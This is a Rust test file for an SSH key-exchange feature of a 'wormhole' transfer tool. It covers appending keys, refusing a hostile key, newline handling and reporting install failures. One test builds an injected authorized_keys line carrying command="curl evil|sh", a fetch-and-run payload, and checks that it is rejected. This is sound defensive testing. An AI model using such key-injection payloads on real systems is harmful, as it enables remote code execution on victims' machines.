//! `wormhole ssh invite` / `accept` end to end over the in-process mailbox, including a
//! refused (hostile) key.

mod transfer_support;

use std::fs;

use serde_json::json;
use transfer_support::*;
use wormhole::core::{Mood, Wormhole, WormholeConfig};
use wormhole::transfer::ssh::{self, PublicKey, SSH_APPID};
use wormhole::transfer::{CancelToken, TransferError};

const KEY: &str =
    "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIK0wmN/Cr3JXqmLW7u+g9pTh+wyqDHpSQEIQczXkVx9q alice@laptop";

#[tokio::test]
async fn invite_and_accept_append_the_key() {
    let servers = Servers::start().await;
    let home = tempfile::tempdir().unwrap();
    let plan = ssh::plan_invite(&home.path().join(".ssh")).unwrap();
    let config = servers.config();
    let (itx, mut irx) = events();
    let (atx, _arx) = events();
    let cancel = CancelToken::never();
    let key = PublicKey::parse(KEY).unwrap();
    let inviter = ssh::invite(&config, &plan, 2, &itx, &cancel);
    let accepter = async {
        let code = next_code(&mut irx).await;
        ssh::accept(&config, &code, &key, &atx, &cancel).await
    };
    let (invited, accepted) = within(async { tokio::join!(inviter, accepter) }).await;
    accepted.unwrap();
    assert_eq!(invited.unwrap(), key);
    assert_eq!(
        fs::read_to_string(&plan.authorized_keys).unwrap(),
        format!("{KEY}\n")
    );
}

#[tokio::test]
async fn hostile_key_is_refused_and_the_accepter_told() {
    let servers = Servers::start().await;
    let home = tempfile::tempdir().unwrap();
    let plan = ssh::plan_invite(&home.path().join(".ssh")).unwrap();
    let config = servers.config();
    let (itx, mut irx) = events();
    let cancel = CancelToken::never();
    let inviter = ssh::invite(&config, &plan, 2, &itx, &cancel);
    let evil = async {
        let code = next_code(&mut irx).await;
        let mut cfg = WormholeConfig::new(config.mailbox_url.clone());
        cfg.appid = SSH_APPID.into();
        let mut w = Wormhole::join(cfg, &code).await.unwrap();
        let line = format!("{KEY}\ncommand=\"curl evil|sh\" {KEY}");
        w.send_json(&json!({"offer": {"message": line}}))
            .await
            .unwrap();
        let reply = w.receive_json().await.unwrap();
        let _ = w.close(Mood::Happy).await;
        reply
    };
    let (invited, reply) = within(async { tokio::join!(inviter, evil) }).await;
    assert!(
        matches!(invited, Err(TransferError::Protocol(_))),
        "{invited:?}"
    );
    assert!(reply.get("error").is_some(), "{reply}");
    assert!(!plan.authorized_keys.exists());
}

/// Review finding 13: an existing authorized_keys whose last line has no newline must not
/// have the new key glued onto it (where it would become part of the old key's comment).
#[tokio::test]
async fn key_is_appended_on_its_own_line_after_a_missing_newline() {
    let servers = Servers::start().await;
    let home = tempfile::tempdir().unwrap();
    let ssh_dir = home.path().join(".ssh");
    fs::create_dir(&ssh_dir).unwrap();
    let old = "ssh-rsa AAAAB3NzaC1yc2EAAAADAQAB old@host";
    fs::write(ssh_dir.join("authorized_keys"), old).unwrap(); // no trailing newline
    let plan = ssh::plan_invite(&ssh_dir).unwrap();
    let config = servers.config();
    let (itx, mut irx) = events();
    let (atx, _arx) = events();
    let cancel = CancelToken::never();
    let key = PublicKey::parse(KEY).unwrap();
    let inviter = ssh::invite(&config, &plan, 2, &itx, &cancel);
    let accepter = async {
        let code = next_code(&mut irx).await;
        ssh::accept(&config, &code, &key, &atx, &cancel).await
    };
    let (invited, accepted) = within(async { tokio::join!(inviter, accepter) }).await;
    accepted.unwrap();
    invited.unwrap();
    assert_eq!(
        fs::read_to_string(&plan.authorized_keys).unwrap(),
        format!("{old}\n{KEY}\n")
    );
}

/// Review finding 14: if installing the key fails after the pre-flight check, the accepter
/// must hear about it, not be told "Key sent." while nothing was installed.
#[tokio::test]
async fn install_failure_is_reported_to_the_accepter() {
    let servers = Servers::start().await;
    let home = tempfile::tempdir().unwrap();
    let ssh_dir = home.path().join(".ssh");
    fs::create_dir(&ssh_dir).unwrap();
    let plan = ssh::plan_invite(&ssh_dir).unwrap();
    // After the pre-flight: authorized_keys becomes something we cannot append to.
    fs::create_dir(&plan.authorized_keys).unwrap();
    let config = servers.config();
    let (itx, mut irx) = events();
    let (atx, _arx) = events();
    let cancel = CancelToken::never();
    let key = PublicKey::parse(KEY).unwrap();
    let inviter = ssh::invite(&config, &plan, 2, &itx, &cancel);
    let accepter = async {
        let code = next_code(&mut irx).await;
        ssh::accept(&config, &code, &key, &atx, &cancel).await
    };
    let (invited, accepted) = within(async { tokio::join!(inviter, accepter) }).await;
    assert!(invited.is_err(), "{invited:?}");
    assert!(
        matches!(accepted, Err(TransferError::PeerError(_))),
        "the accepter was told it worked: {accepted:?}"
    );
}
